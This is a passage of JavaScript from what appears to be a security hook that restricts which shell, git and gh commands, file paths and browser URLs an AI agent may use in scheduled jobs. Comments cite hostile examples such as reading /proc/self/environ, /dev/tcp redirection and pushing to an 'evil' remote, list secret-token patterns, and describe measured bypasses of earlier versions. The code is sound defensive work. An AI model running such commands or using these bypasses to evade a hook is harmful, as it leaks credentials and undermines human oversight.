    while (i < tokens.length && tokens[i].startsWith("-")) i++;
  }
  return tokens[i];
}
const isClonePluginPath = (w) =>
  typeof w === "string" &&
  [w, posix.normalize(w)].some((t) => CLONE_PLUGIN_PATH_RE.test(t) || CLONE_PLUGIN_ABS_PATH_RE.test(t));

// The entries of `patterns` a path hits, testing the raw path AND its posix.normalize form.
// Normalising can only add denies: a doubled or `.` separator (`.config//git/config`,
// `/run/./secrets/x`, `/usr/local//share/soleur/…`) defeats a pattern that needs two segments to be
// adjacent on the raw string (#12757). Used by the read gate, the write gate and the metric.
function pathPatternMatches(patterns, p) {
  if (typeof p !== "string" || !p) return [];
  const targets = [p, posix.normalize(p)];
  return patterns.filter((re) => targets.some((t) => re.test(t)));
}
const protectedWriteMatches = (p) => pathPatternMatches(WRITE_PROTECTED_PATTERNS, p);

// A path argument that is present but not a string is refused, not coerced: the pattern gates
// above only see strings, and before #12757 `re.test([path])` coerced an array and denied it.
const nonStringPath = (p) => p !== undefined && p !== null && p !== "" && typeof p !== "string";

// The #12757 rule a write deny is attributable to: only when every pattern the target hit is a
// new one (a path an older rule already denied is not a new-rule deny). Gated on membership in
// WRITE_PROTECTED_PATTERNS, so removing an entry from the gate removes it from the metric too.
function newWriteRule(matches) {
  if (!matches.length || !matches.every((re) => NEW_WRITE_RULES.has(re))) return null;
  return NEW_WRITE_RULES.get(matches[0]);
}

// Quote-stripping helpers for metachar detection. Shell semantics:
//   - single-quoted spans are fully literal → strip for ALL metachar checks
//     (so `gh api '...' --jq '.[] | {n}'` is not falsely denied — P1-F).
//   - double-quoted spans keep `$(`/`` ` ``/`${` ACTIVE but make `|`/`>`/`<`/`&`
//     literal → strip only for the control-metachar check, KEEP for the
//     substitution check (so `"$(cat .git/config)"` is still denied).
// Returns null on an unbalanced quote (→ caller denies).
function stripQuoted(command, { stripDouble }) {
  let out = "";
  let quote = null;
  for (let i = 0; i < command.length; i++) {
    const ch = command[i];
    if (quote) {
      if (ch === quote) quote = null;
      else if (quote === '"' && !stripDouble) out += ch; // keep dq contents for subst check
      // else: inside a stripped quote span → drop
    } else if (ch === "'" || ch === '"') {
      quote = ch;
    } else {
      out += ch;
    }
  }
  if (quote) return null; // unbalanced quote
  return out;
}

// Shell metacharacters that enable command substitution / obfuscation /
// redirection / piping / backgrounding. Their presence (OUTSIDE quoting that
// neutralizes them) is an unconditional deny — no Tier-1 cron verb needs them,
// and they are the primary bypass of a leading-verb allowlist
// (`gh issue list && cat /proc/self/environ`, `"$(...)"`, `> /dev/tcp/...`).
// `&&` / `||` / `;` are chain operators handled by segment-splitting.
// Returns a deny reason string, or null if clean.
// #12757 fix round 2 — a backslash outside single quotes. Bash treats `\'`, `\"`, `\{` and `\}` as literal characters,
// but stripQuoted() and the brace check read them as quote or group boundaries, so an escaped quote could hide a
// `{,-a}` (or anything else) inside a span the hook thought was quoted. With no backslash outside single quotes, the
// hook's quote tracking is the same as bash's. Inside single quotes a backslash is literal in bash, so a quoted
// `--jq '"\(.number)"'` stays allowed. Fix round 3: an unquoted `$'…'` (ANSI-C) or `$"…"` (locale) quote is refused
// too. Inside `$'…'` bash reads `\'` as a literal quote, so `$'\'' $(cmd) #'` looked like two closed single-quoted
// spans to the hook while bash ran `$(cmd)`; and `$'-a'` reached git as `-a` past the raw-token rules.
function shellQuotingReason(command) {
  let q = null;
  for (let i = 0; i < command.length; i++) {
    const c = command[i];
    if (q === "'") {
      if (c === "'") q = null;
    } else if (c === "\\") return "backslash escape outside single quotes -- put literal text in '...' instead";
    else if (q === '"') {
      if (c === '"') q = null;
    } else if (c === "$" && (command[i + 1] === "'" || command[i + 1] === '"'))
      return "$'...' or $\"...\" quoting -- use plain '...' quotes";
    else if (c === "'" || c === '"') q = c;
  }
  return null;
}

function dangerousMetacharReason(command) {
  if (/[\n\r]/.test(command)) return "multiline command";
  const quotingReason = shellQuotingReason(command);
  if (quotingReason) return quotingReason;
  // substitution: active even inside double quotes → strip only single quotes
  const substScan = stripQuoted(command, { stripDouble: false });
  if (substScan === null) return "unbalanced quote";
  if (/`/.test(substScan)) return "backtick substitution";
  if (/\$\(/.test(substScan)) return "$(...) substitution";
  if (/\$\{/.test(substScan)) return "${...} expansion";
  // A BARE `$NAME` expands too (double quotes do not stop it) and the spawn env
  // carries the installation token and the API key (`buildSpawnEnv`), so
  // `gh issue create --title "$GH_TOKEN"` would post the secret to the public
  // repo with no file read at all. Deny any `$` that starts an expansion
  // (`$name`, `$1`, `$?`, `$$`, `$@`, `$*`, `$#`, `$!`, `$-`); a literal `$`
  // inside single quotes was stripped above and stays allowed.
  if (/\$[A-Za-z_0-9?$@*#!-]/.test(substScan)) return "$VAR expansion";
  // #12757 fix round 4 — any other `$` that is not followed by whitespace or the end is refused too: `$[expr]` is
  // bash's legacy arithmetic expansion, and `git status $[GIT_CONFIG_GLOBAL=0]` reassigned the exported pin (measured:
  // core.fsmonitor code execution). A deny-list of `$` forms kept missing one, so this closes the class.
  if (/\$(?![\s"]|$)/.test(substScan)) return "$ expansion";
  if (/<\(|>\(/.test(substScan)) return "process substitution";
  // control metachars: literal inside any quote → strip single AND double
  const ctrlScan = stripQuoted(command, { stripDouble: true });
  if (ctrlScan === null) return "unbalanced quote";
  if (/[<>]/.test(ctrlScan)) return "redirection";
  if (/(^|[^|])\|([^|]|$)/.test(ctrlScan)) return "pipe";
  if (/(^|[^&])&([^&]|$)/.test(ctrlScan)) return "background &";
  // #12757 fix rounds — unquoted brace expansion. Bash expands `{,~/.config/git}` to `~/.config/git` (then `~`) AFTER
  // the hook has read the raw token, so every raw-token rule (worktree path, `git add .`, `commit -a`) could be
  // re-spelled past (measured: `git worktree add -b x {,~/.config/git}` planted the ignore file). A regex for the
  // expanding forms missed nested lists (`{-a,-m{}}`), so ANY unquoted `{` is refused; a quoted `--jq '{…}'` was
  // stripped above and stays allowed.
  if (/\{/.test(ctrlScan)) return "brace expansion -- quote any literal { } text";
  // Fix round 5 — unquoted pathname expansion, the same class: bash globs `-?` / `--*` into a file the agent wrote
  // named `-A` or `--all` (measured: a whole-tree stage), and `? ??` into most of the tree, after the hook read the
  // raw word. Quoted text is git's own pathspec matching, checked per verb below.
  if (/[*?[]|[!@+]\(/.test(ctrlScan)) return "pathname expansion -- quote any literal * ? [ text";
  // Fix round 6 — unquoted tilde expansion at a word start or after `=`/`:` (`~`, `~+` = $PWD, `~-`, `~user`):
  // `git add ~+` staged the whole tree past the absolute-path rule. A mid-word `~` (`HEAD~1`) is not expanded.
  if (/(^|[\s=:])~/.test(ctrlScan)) return "tilde expansion -- use a path relative to the clone";
  return null;
}

// Split a (metachar-free) compound command into segments on && ; ||.
//
// LINEAR: split on the bare separators and trim afterwards. The previous
// `/\s*(?:&&|\|\||;)\s*/` re-scanned the whole whitespace run from every start
// position and took seconds on a command padded with spaces (a 30k-space command
// cost 3.8 s, 100k about 25 s); `String.trim` is linear.
//
// Consumers: `decide()` here, and `cron-gh-output-framing-hook.mjs`, which imports this
// function and `tokenize` at runtime (#11076). The posture is inverted there: a null token
// list or a throw means "no annotation", not deny, so a change that makes either one throw
// or return null on a new shape keeps containment safe and silently turns framing off for
// that shape. Guarded by the AC2 rows and the differential in
// `test/server/inngest/cron-gh-output-framing-hook.test.ts`.
export function splitSegments(command) {
  return command
    .split(/&&|\|\||;/)
    .map((s) => s.trim())
    .filter(Boolean);
}

// Tokenize a single simple command the way bash does, so the tokens every check
// below judges are the tokens gh receives: a quoted argument like
// `--jq '.[] | {n}'` is ONE token (its inner `|` is data), a backslash escapes
// the next character outside quotes (so `i\ssues` is `issues` and `title\=x`
// is `title=x`) and inside double quotes only before `$` `\x60` `"` `\`, a
// `#` that starts a word begins a comment (so `# --label meta/machinery` is
// never a label token), and only space and tab separate words (bash does not
// split on \f, \v or U+00A0; JS `\s` does). Returns null on an unbalanced
// quote (→ caller denies).
//
// Consumers: `decide()` here and `cron-gh-output-framing-hook.mjs` (see `splitSegments`).
export function tokenize(segment) {
  const tokens = [];
  let cur = "";
  let quote = null;
  let sawAny = false;
  for (let i = 0; i < segment.length; i++) {
    const ch = segment[i];
    if (quote === "'") {
      if (ch === "'") quote = null;
      else cur += ch;
      sawAny = true;
    } else if (quote === '"') {
      if (ch === '"') quote = null;
      else if (ch === "\\" && /[$`"\\]/.test(segment[i + 1] ?? "")) cur += segment[++i];
      else cur += ch;
      sawAny = true;
    } else if (ch === "'" || ch === '"') {
      quote = ch;
      sawAny = true;
    } else if (ch === "\\") {
      if (i + 1 < segment.length) cur += segment[++i];
      sawAny = true;
    } else if (ch === "#" && !cur && !sawAny) {
      break; // a comment runs to the end of the segment
    } else if (ch === " " || ch === "\t") {
      if (cur || sawAny) {
        tokens.push(cur);
        cur = "";
        sawAny = false;
      }
    } else {
      cur += ch;
      sawAny = true;
    }
  }
  if (quote) return null; // unbalanced quote → deny
  if (cur || sawAny) tokens.push(cur);
  return tokens;
}

// Argument-injection / egress-via-allowed-verb denials that apply even when the
// leading verb is allowlisted (SECURITY PANEL P0-B). Returns a deny reason or
// null if clean.
// `-F` is a body/notes file flag on the gh subcommands the allowlists hold; on `gh api` (and `gh workflow
// run`) it is a field flag (#12847 fix round 2; no allowlist holds `gh workflow run`).
const isGhBodyCommand = (tokens) => tokens[0] === "gh" && tokens[1] !== "api";

// #12847 escalation — the path value of every body-file spelling argumentInjectionReason refuses:
// `--body-file X`, `--body-file=X`, `-F X` / `-F<X>` / `-F=<X>` / `-wF X` / `-wF<X>` (gh body commands),
// `--input[=]X`, `--recover[=]X`, `--attach[=]X`. The off-host metric (classifyNewRuleDeny) judges these values, so a secret
// body file counts as body-file-secret-path whichever check refused the command first (not `--attach .env#label`: refused, not counted).
function bodyFileValues(tokens) {
  const ghBody = isGhBodyCommand(tokens);
  const values = [];
  for (let i = 0; i < tokens.length; i++) {
    const t = tokens[i];
    if (t === "--body-file" || t === "--input" || t === "--recover" || t === "--attach" || (ghBody && /^-[A-Za-z]*F$/.test(t))) {
      values.push(tokens[i + 1] || "");
      continue;
    }
    const eq = /^--(body-file|input|recover|attach)=(.*)$/s.exec(t);
    if (eq) values.push(eq[2]);
    const attached = ghBody ? /^-[A-Za-z]*F=?(.+)$/s.exec(t) : null;
    if (attached) values.push(attached[1]);
  }
  return values;
}

const ATTACHED_F_HINT = "-- put a space after -F (-F <path>), or reword a --title/--body value that starts with -F";

function argumentInjectionReason(tokens) {
  const ghBody = isGhBodyCommand(tokens);
  for (let i = 0; i < tokens.length; i++) {
    const t = tokens[i];
    // #14892: gh 2.108.0 uploads the file --attach names and checks only the ending of its name, which a link can carry. No job
    // needs it, so it is refused whatever the path.
    if (/^--attach(?:=|$)/.test(t)) return "file upload via --attach -- attach no file; put the text in the body";
    // gh/curl-style file-as-body flags read a file the model never saw and post
    // it to the public repo: --body-file <path>, -F field=@file, --field f=@f,
    // -f body=@file, gh's `@-`/`@file` value forms.
    if (t === "--body-file" || t === "-F" || t === "--field" || t === "-f") {
      const v = tokens[i + 1] || "";
      if (v.includes("@") || /\.\.|\/(proc|etc|root|home)(\/|$)|\.git|\.env/.test(v))
        return t === "-f"
          ? "file-as-arg via -f -- a -f value may not contain @, .git, .env, .., or a /proc, /etc, /root or /home path; reword it, or file with gh issue create --body-file <relative path>"
          : `file-as-arg via ${t}`;
    }
    // #12847 fix round (security P1) — gh reads a body or input file itself, so the paths the Read gate
    // refuses are refused here too (storage-state.json, a spawn HOME's .claude/ transcripts, hosts.yml,
    // /run/secrets). A file path is never shell-expanded here (`~`, `$` are refused earlier).
    if (
      (t === "--body-file" || t === "--input" || t === "--recover" || (t === "-F" && ghBody)) &&
      pathPatternMatches(BODY_FILE_SECRET_PATTERNS, tokens[i + 1] || "").length
    )
      return `${BODY_FILE_SECRET_REASON} ${t} ${BODY_FILE_SECRET_HINT}`;
    const eqFile = /^--(input|recover)=(.*)$/s.exec(t);
    if (eqFile && pathPatternMatches(BODY_FILE_SECRET_PATTERNS, eqFile[2]).length)
      return `${BODY_FILE_SECRET_REASON} --${eqFile[1]}= ${BODY_FILE_SECRET_HINT}`;
    // #12847 escalation (security P3) — the check above is lexical (raw + posix.normalize) but gh opens the path
    // physically: `/dev/fd` links to `/proc/self/fd`, so `/dev/fd/../environ` is `/proc/self/environ` while
    // normalize reads `/dev/environ`. A `..` segment is refused here, as the --body-file / -F guard refuses it.
    if ((t === "--input" || t === "--recover") && (tokens[i + 1] || "").split("/").includes(".."))
      return `file-as-arg via ${t} (a .. segment)`;
    if (eqFile && eqFile[2].split("/").includes("..")) return `file-as-arg via --${eqFile[1]}= (a .. segment)`;
    // An attached or clustered short -F (`-F<path>`, `-F=<path>`, `-wF <path>`) would skip every check above.
    // Checked on EVERY token, flag values included. A "previous token is a value flag" skip was tried and is
    // unsound: `--title --label -F<path>` makes `--label` the title and gh still reads the file (#12847 round 4,
    // measured on gh 2.104.0). Accepted over-deny: a title or body that starts with `-F` is refused; use a body file.
    // Refused whatever the path; the off-host metric still counts one as body-file-secret-path when its
    // value is a secret path (bodyFileValues).
    if (ghBody && /^-[A-Za-z]*F./.test(t)) return `file-as-arg via attached -F ${ATTACHED_F_HINT}`;
    if (ghBody && /^-[A-Za-z]+F$/.test(t)) return `file-as-arg via clustered -F ${ATTACHED_F_HINT}`;
    if (/^--body-file=/.test(t)) return "file-as-arg via --body-file=";
    if (/=@/.test(t) || /^@/.test(t)) return "@file argument";
    // VAR=val prefix (env indirection before the verb) — leading token only
    if (i === 0 && /^[A-Za-z_][A-Za-z0-9_]*=/.test(t))
      return "env-assignment prefix";
  }
  return null;
}

// #11076 K1' — one branch-name token: leading alphanumeric, then [A-Za-z0-9._/-]; no `..`,
// `//` or `@{`; not ending in `/`, `.` or `.lock`. Never read as a path by the admitted forms.
function isBranchName(t) {
  if (typeof t !== "string" || !/^[A-Za-z0-9][A-Za-z0-9._/-]*$/.test(t)) return false;
  if (t.includes("..") || t.includes("//") || t.includes("@{")) return false;
  return !(t.endsWith("/") || t.endsWith(".") || t.endsWith(".lock"));
}

// git sub-commands that surface the tokenized remote URL or redirect the authed
// remote — denied regardless of the allowlist (SECURITY PANEL P0-B).
function gitVerbReason(tokens) {
  if (tokens[0] !== "git") return null;
  const sub = tokens[1];
  if (sub === "config") return "git config (reveals remote.origin.url token)";
  if (sub === "remote") return "git remote (set-url/get-url leaks/redirects token)";
  if (sub === "ls-remote") return "git ls-remote (prints remote URL)";
  if (sub === "push") {
    // `--repo <url>` / `--repo=<url>` is documented as equivalent to the
    // positional <repository> arg (git push --help). A `-`-prefixed token
    // escapes the positional filter below, so check it explicitly — else
    // `git push --repo=https://evil/x` is an egress channel past the
    // origin-only enforcer (security-sentinel P1).
    for (let i = 2; i < tokens.length; i++) {
      const t = tokens[i];
      if (t === "--repo") {
        if ((tokens[i + 1] ?? "") !== "origin")
          return "git push --repo to a non-origin remote";
      } else if (t.startsWith("--repo=")) {
        if (t.slice("--repo=".length) !== "origin")
          return "git push --repo= to a non-origin remote";
      }
    }
    // a positional push target must be exactly `origin` (or omitted → default).
    const rest = tokens.slice(2).filter((t) => !t.startsWith("-"));
    if (rest.length && rest[0] !== "origin")
      return `git push to non-origin remote '${rest[0]}'`;
  }
  // #5091 — blanket staging denied. The ephemeral workspace carries
  // expected-dirty scaffolding (.claude/ overlay), and blanket flags staged
  // 654 structural deletions into destructive PR #5026. Flag-position-
  // independent: clustered short flags (-fA, -vA) explode to chars; bare
  // `.`/`:/` pathspecs and a literal `*` token stage the whole tree.
  if (sub === "add") {
    const scoped = "stage only the specific files you edited: git add <path> [<path>...]";
    for (let i = 2; i < tokens.length; i++) {
      const t = tokens[i];
      if (t === "--") continue;
      if (t.startsWith("--")) {
        // git accepts any unambiguous prefix of a long option (`--al` is `--all`), and --no-ignore-removal is --all.
        const isPrefix = (long) => t.length >= 3 && long.startsWith(t.split("=")[0]);
        if (isPrefix("--all") || isPrefix("--update") || isPrefix("--no-ignore-removal") || isPrefix("--pathspec-from-file"))
          return `blanket git-add flag ${t} denied — ${scoped}`;
        continue;
      }
      if (t.startsWith("-") && t.length > 1) {
        if (/[Au]/.test(t.slice(1)))
          return `blanket git-add flag ${t} denied — ${scoped}`;
        continue;
      }
      const path = t.replace(/^\.\//, "");
      // `./.`, `.//`, `./././` all resolve to the tree root; `?`, `[` and extglob are pathname expansion bash runs on
      // the raw word after the hook has read it (`git add ? ?? ???` stages almost every file).
      const rootish = t.replace(/\/+$/, "").replace(/^(\.\/+)+/, "").replace(/\/+$/, "");
      // Only `*` here: unquoted globs were refused as a metachar, and a quoted `[id]` is a Next.js route path git
      // matches literally (a quoted `*` is git's own match-everything pathspec).
      if (rootish === "." || rootish === "" || path.startsWith(":") || t.includes("*"))
        return `git-add pathspec '${t}' denied (stages the whole tree) — ${scoped}`;
      // Absolute paths resolve back into the clone (`git add /abs/cwd` ===
      // `git add .`) and dodge every relative-form check above — no
      // legitimate scoped add in an ephemeral clone uses one.
      if (t.startsWith("/"))
        return `git-add pathspec '${t}' denied (absolute paths can stage the whole tree) — ${scoped}`;
      if (path === ".claude" || path.startsWith(".claude/"))
        return `git-add pathspec '${t}' denied (.claude/ is run-scoped workspace scaffolding, never commit it) — ${scoped}`;
    }
  }
  // #12757 (CTO F2) — `git worktree add|move <path>` writes a whole tree at <path>, so it is a
  // write and must not land outside the clone or on a protected path (`git worktree add
  // ~/.config/git <branch>` plants a committed ignore/attributes file, measured). The skill's
  // form is relative (`.worktrees/bot-fix-<N>-<slug>`); a branch or commit-ish never trips this.
  if (sub === "worktree" && (tokens[2] === "add" || tokens[2] === "move")) {
    for (const t of tokens.slice(3)) {
      if (t.startsWith("-")) continue;
      if (t.startsWith("/") || t.startsWith("~") || t.startsWith("$") || t.split("/").includes("..") || protectedWriteMatches(t).length)
        return `git worktree ${tokens[2]} path '${t.slice(0, 60)}' denied (outside the clone or protected) -- use a relative path under .worktrees/`;
    }
  }
  // #11076 review (CTO K1') — an allow-list, not a deny-list. In the depth-1 clone the hooks
  // run from tracked files, and checkout/switch/restore can delete or revert them (`--orphan`,
  // `--no-overlay <tree> <dir>`, globs, parent folders, abbreviated long options such as
  // `--orph`), after which a missing hook fails open. A deny-list cannot keep up with git's
  // option parsing, so only three branch forms are admitted, none of which reads a path:
  // `git checkout [-q] -b <branch>`, `git switch [-q] -c <branch>`, `git switch [-q] <branch>`.
  // A bare `git checkout <name>` is a path restore when no branch has that name, so changing
  // branch goes through `switch`. `git restore` is denied in every form.
  if (sub === "checkout" || sub === "switch" || sub === "restore") {
    const use =
      "create a branch with `git checkout -b <branch>` or `git switch -c <branch>`; change branch with `git switch <branch>`";
    if (sub === "restore") return `git restore denied (can revert the run's hook files) — ${use}`;
    const args = tokens.slice(2);
    while (args[0] === "-q" || args[0] === "--quiet") args.shift();
    const create = sub === "checkout" ? "-b" : "-c";
    const branch = args[0] === create ? args[1] : sub === "switch" ? args[0] : undefined;
    const expected = args[0] === create ? 2 : 1;
    if (args.length !== expected || !isBranchName(branch))
      return `git ${sub} form denied (only branch creation or a branch switch is admitted; other forms can remove or revert the run's hook files) — ${use}`;
  }
  // `commit -a`/`--all` stages every tracked modification/deletion without
  // any `git add` at all — the same blanket vector through a side door.
  if (sub === "commit") {
    for (let i = 2; i < tokens.length; i++) {
      const t = tokens[i];
      if (t.length >= 4 && "--pathspec-from-file".startsWith(t.split("=")[0]) && t.split("=")[0].length >= 11)
        return "git commit --pathspec-from-file denied (commits paths listed in a file the agent wrote) — commit only files you explicitly staged";
      if (t.length >= 4 && "--all".startsWith(t.split("=")[0]))
        return "git commit --all denied (stages every tracked change, bypassing scoped add) — commit only files you explicitly staged";
      if (t.startsWith("-") && !t.startsWith("--") && t.slice(1).includes("a"))
        return `git commit ${t} denied (the -a flag stages every tracked change, bypassing scoped add) — commit only files you explicitly staged`;
    }
    // Fix round 6 — a positional pathspec makes git commit record the listed paths' working-tree content and ignore
    // the index (git-commit(1)), so `git commit -m x .` is `commit -a`. The skill commits only what it staged, so any
    // pathspec is refused. Skip the value of each value-taking option (git also accepts long-option prefixes).
    const VALUE_SHORT = "mFCct";
    const VALUE_LONG = ["--author", "--date", "--message", "--file", "--reuse-message", "--reedit-message", "--fixup", "--squash", "--template", "--cleanup", "--trailer"];
    for (let i = 2; i < tokens.length; i++) {
      const t = tokens[i];
      if (t === "--" || !t.startsWith("-") || t === "-")
        return `git commit pathspec '${t.slice(0, 60)}' denied (a commit pathspec commits those paths' working-tree content, bypassing scoped add) — stage with git add <path>, then git commit -m "..."`;
      if (t.startsWith("--")) {
        if (!t.includes("=") && t.length >= 4 && VALUE_LONG.some((l) => l.startsWith(t))) i++;
        continue;
      }
      const cluster = t.slice(1);
      // `-S`/`-u` take an OPTIONAL attached value, so the rest of the cluster is theirs (`-Sc` is key id "c").
      const at = [...cluster].findIndex((c) => "mFCctSu".includes(c));
      if (at === cluster.length - 1 && VALUE_SHORT.includes(cluster[at])) i++;
    }
  }
  return null;
}

// #12757 F1. The allowlist matches normalizeSegmentWhitespace(tokens.join(" ")), but every git/gh
// rule here (gitVerbReason, the gh api dot-segment branch, the filing gate) reads RAW tokens at
// fixed positions. Every git/gh allowlist line is a plain `git <sub>`, `gh <group> <verb>` or
// `gh api <path>` (CRON_BASH_ALLOWLISTS; the hook test's allowlist census keeps that true), so
// requiring the raw command words at those positions to be plain makes the two views agree on
// every word a rule keys on. Fail closed. An NBSP is invisible to the agent that typed it, so the
// reason names the word's position and shows it with non-printing characters escaped.
const COMMAND_WORD_RE = /^[A-Za-z0-9-]+$/;
const visibleWord = (w) =>
  w === undefined
    ? "missing"
    : JSON.stringify(w.slice(0, 60)).replace(/[^\x20-\x7e]/g, (c) => "\\u" + c.charCodeAt(0).toString(16).padStart(4, "0"));
function commandWordShapeReason(tokens) {
  const norm = normalizeSegmentWhitespace(tokens.join(" ")).split(" ");
  const verb = norm[0];
  if (verb !== "git" && verb !== "gh") return null;
  const isApi = verb === "gh" && norm[1] === "api";
  const n = verb === "git" || isApi ? 2 : 3;
  const form = verb === "git" ? "git <sub>" : isApi ? "gh api <path>" : "gh <group> <verb>";
  for (let i = 0; i < n; i++) {
    const w = tokens[i];
    if (w === undefined)
      return `incomplete ${verb} command (word #${i + 1} missing) -- write the whole \`${form}\``;
    // Moving a git global option after the sub-command changes its meaning (`git log -C` is copy
    // detection, `git commit -c` reuses a message), so the git reason says drop, not move.
    if (i > 0 && w.startsWith("-"))
      return verb === "git"
        ? `git global option before the sub-command (word #${i + 1} ${visibleWord(w)}) is not permitted -- drop it: git already runs in the repo, and identity and config are platform-managed; if git fails without it, report the failure instead of retrying`
        : `flag before the sub-command in a gh command (word #${i + 1} ${visibleWord(w)}) -- write \`${form}\` first, then flags`;
    if (i === 0 ? w !== verb : !COMMAND_WORD_RE.test(w))
      return `irregular command word in a ${verb} command (word #${i + 1} ${visibleWord(w)}) -- write \`${form}\` with plain spaces and no quotes around the command words`;
  }
  // The gh api path is the word the dot-segment check and the filing gate read; both split it on
  // whitespace, so a space inside a quoted path would hide a `..` segment or an issues collection.
  if (isApi && typeof tokens[2] === "string" && /\s/.test(tokens[2]))
    return `whitespace inside the gh api path (word #3 ${visibleWord(tokens[2])}) -- write the path with no spaces`;
  return null;
}

function loadAllowlist(path) {
  if (!path) return null; // no allowlist file → deny-all (fail-closed)
  try {
    return readFileSync(path, "utf-8")
      .split("\n")
      .map((l) => l.trim())
      .filter((l) => l && !l.startsWith("#"));
  } catch {
    return null; // unreadable → deny-all (fail-closed)
  }
}

// Collapse every whitespace run (JS `\s`, so NBSP and other Unicode spaces too) to one space.
// Consumers: `segmentMatchesAllowlist()` here and `cron-gh-output-framing-hook.mjs`, which
// matches gh reads on the same normalised text containment admitted (#11076 review K2).
export function normalizeSegmentWhitespace(segment) {
  return segment.replace(/\s+/g, " ").trim();
}

function segmentMatchesAllowlist(segment, allowPrefixes) {
  // normalize internal whitespace for prefix comparison
  const norm = normalizeSegmentWhitespace(segment);
  // A match requires a SEPARATOR after the allowlisted prefix — never a bare
  // continuation of the prefix's final token. The bare `startsWith(p)` clause
  // that was here let `bash …/worktree-manager.sh-pwn` prefix-match the
  // allowlisted `bash …/worktree-manager.sh`, so a prompt-injected model could
  // Write a sibling exfil script then bash it → ALLOW. (Ref #5199 review)
  //
  // The accepted separators are:
  //   - exact equality (a bare allowlisted verb, e.g. `git status`);
  //   - a following SPACE (`verb <space> args`, the common form);
  //   - the prefix itself ENDING in `/` (a path-boundary separator) — this
  //     keeps directory-scoped prefixes like `gh api repos/jikig-ai/soleur/`
  //     matching `gh api repos/jikig-ai/soleur/milestones?…` (a new path
  //     segment under the allowed dir), while STILL denying `.sh-pwn` (the
  //     `.sh` prefix ends in `h`, not `/`, so no bare continuation is allowed).
  return allowPrefixes.some(
    (p) =>
      norm === p ||
      norm.startsWith(p + " ") ||
      (p.endsWith("/") && norm.startsWith(p)),
  );
}

// ---- per-cron policy parsing (#5199 — file-driven mcp__* relaxation) --------
//
// The hook never receives cronName (its only input is the allowlist FILE path),
// so per-cron MCP policy MUST be encoded IN the allowlist file. Two directive
// line shapes extend the bash-prefix format (the rest are bash prefixes):
//   `mcp-allow <tool-name>`   → that exact mcp__* tool is permitted for this cron
//   `navigate-origin <origin>`→ the ONLY origin browser_navigate may load
// A cron whose file carries NO directive lines (every existing cron today) gets
// an empty mcpAllow set + null navigateOrigin → every mcp__* stays catch-all
// denied (the cross-cron negative test asserts this). Directives are NOT bash
// prefixes — they never enter the bash allowlist.
export const NO_FILE_TOOLS_DIRECTIVE = "no-file-tools";

// The tools the `no-file-tools` directive removes: everything that can read,
// search, write or edit a file, plus the two classes (sub-agents, skills) that
// would otherwise reach those tools through delegation. NotebookEdit is absent on
// purpose: it is not a recognised class here, so the catch-all below already
// denies it with or without the directive.
const NO_FILE_TOOL_NAMES = new Set([
  "Read",
  "Glob",
  "Grep",
  "Write",
  "Edit",
  "MultiEdit",
  "Task",
  "Agent",
  "Skill",
]);

export function parseAllowlist(lines) {
  const bash = [];
  const mcpAllow = new Set();
  let navigateOrigin = null;
  // #8076 / ADR-216 addendum — the third directive shape. Written by the
  // substrate ONLY for the crons whose run completion is verified by their own
  // scheduled issue (`resolveOutputAwareOk` callers + legal-audit). Last match
  // wins, like navigate-origin. Absent for every other cron, so the run-report
  // exit below is unreachable there.
  let runReportLabel = null;
  // #7122 — the fourth directive shape, a bare flag line. Written by the substrate
  // ONLY for the crons in CRON_NO_FILE_TOOLS (the agent can neither read nor write
  // the file). Present => decide() denies every file and sub-agent tool, so a
  // Bash-only agent cannot overwrite an allowlisted script or read a secret path
  // a deny-list failed to anticipate. Absent for every other cron.
  let noFileTools = false;
  for (const line of lines) {
    if (line === NO_FILE_TOOLS_DIRECTIVE) {
      noFileTools = true;
      continue;
    }
    const mcpMatch = /^mcp-allow\s+(\S+)$/.exec(line);
    if (mcpMatch) {
      mcpAllow.add(mcpMatch[1]);
      continue;
    }
    const originMatch = /^navigate-origin\s+(\S+)$/.exec(line);
    if (originMatch) {
      navigateOrigin = originMatch[1];
      continue;
    }
    const rrMatch = /^run-report-label\s+(\S+)$/.exec(line);
    if (rrMatch) {
      runReportLabel = rrMatch[1];
      continue;
    }
    bash.push(line);
  }
  return { bash, mcpAllow, navigateOrigin, runReportLabel, noFileTools };
}

// PREFIX-SHAPED token secrets that must never ride a same-origin URL to the
// allowlisted origin (defense-in-depth atop the secret-read denials — a
// secret-in-URL exfil to app.soleur.ai is the residual leg the content-blind
// egress firewall cannot see). The origin guard below is the load-bearing
// close; this is a best-effort second layer for the allowed origin.
// SCOPE/LIMITS: browserNavigateReason scans the path + search + hash (and
// rejects any userinfo outright), but only matches secrets with a recognizable
// prefix. Notably it does NOT catch a Supabase REFRESH token, which is an
// opaque high-entropy string with no fixed prefix; the JWT pattern below
// catches the Supabase ACCESS token (a JWT) but not the refresh token. The
// storage-state.json read-deny (SECRET_PATH_PATTERNS) is the primary control
// keeping both tokens out of the agent's context in the first place; these
// patterns are not a substitute for it.
const SECRET_QUERY_PATTERNS = [
  /eyJ[A-Za-z0-9_-]{16,}/, // JWT / base64url-JSON header (e.g. Supabase ACCESS token; opaque refresh tokens are NOT matchable)
  /gh[posru]_[A-Za-z0-9._~+/=-]{20,}/, // GitHub PAT / installation / OAuth tokens
  /github_pat_[A-Za-z0-9._~+/=-]{20,}/,
  /sk-ant-[A-Za-z0-9_-]{16,}/, // Anthropic API key
  /sbp_[A-Za-z0-9]{20,}/, // Supabase access token
  /sk_(live|test)_[A-Za-z0-9]{16,}/, // Stripe secret key
  /xox[bapr]-[A-Za-z0-9-]{10,}/, // Slack tokens
];

// browser_navigate is the only mcp tool that takes an arbitrary URL, so it is
// the only mcp egress vector. Enforce: a navigate-origin MUST be pinned, the
// URL MUST parse, carry NO userinfo, its origin MUST equal the pin, and no
// secret may ride the path / query / fragment. Returns a deny reason, or null
// when the navigation is safe.
function browserNavigateReason(toolInput, navigateOrigin) {
  if (!navigateOrigin)
    return "browser_navigate denied (no navigate-origin pinned for this cron)";
  const url = typeof toolInput.url === "string" ? toolInput.url : "";
  if (!url) return "browser_navigate without a URL";
  let parsed;
  try {
    parsed = new URL(url);
  } catch {
    return "browser_navigate with an unparseable URL";
  }
  // Userinfo (`https://<secret>@app.soleur.ai/`) is a same-origin exfil channel
  // a legit audit navigation never needs — deny outright.
  if (parsed.username || parsed.password)
    return "browser_navigate with embedded userinfo (credentials-in-URL)";
  if (parsed.origin !== navigateOrigin)
    return `browser_navigate off-origin (${parsed.origin.slice(0, 60)} != pinned origin)`;
  // Scan path + query + fragment — a secret can ride a path segment to the
  // allowed origin just as easily as a query param.
  const scanTarget = parsed.pathname + parsed.search + parsed.hash;
